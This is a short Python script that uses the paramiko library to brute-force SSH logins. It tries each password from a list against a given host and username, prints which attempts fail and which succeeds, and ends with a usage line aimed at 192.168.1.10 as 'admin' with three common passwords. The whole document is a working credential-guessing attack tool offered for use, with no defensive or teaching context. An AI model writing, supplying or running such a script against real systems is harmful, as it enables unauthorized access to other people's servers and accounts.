import paramiko
def brute_force_ssh(ip, port, username, password_list):
    for password in password_list:
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(ip, port=port, username=username, password=password, timeout=3)
            print(f"[+] Successful login with password: {password}")
            ssh.close()
            return True
        except paramiko.AuthenticationException:
            print(f"[-] Incorrect password: {password}")
    return False

# Usage
passwords = ["password123", "admin", "root"]
brute_force_ssh("192.168.1.10", 22, "admin", passwords)
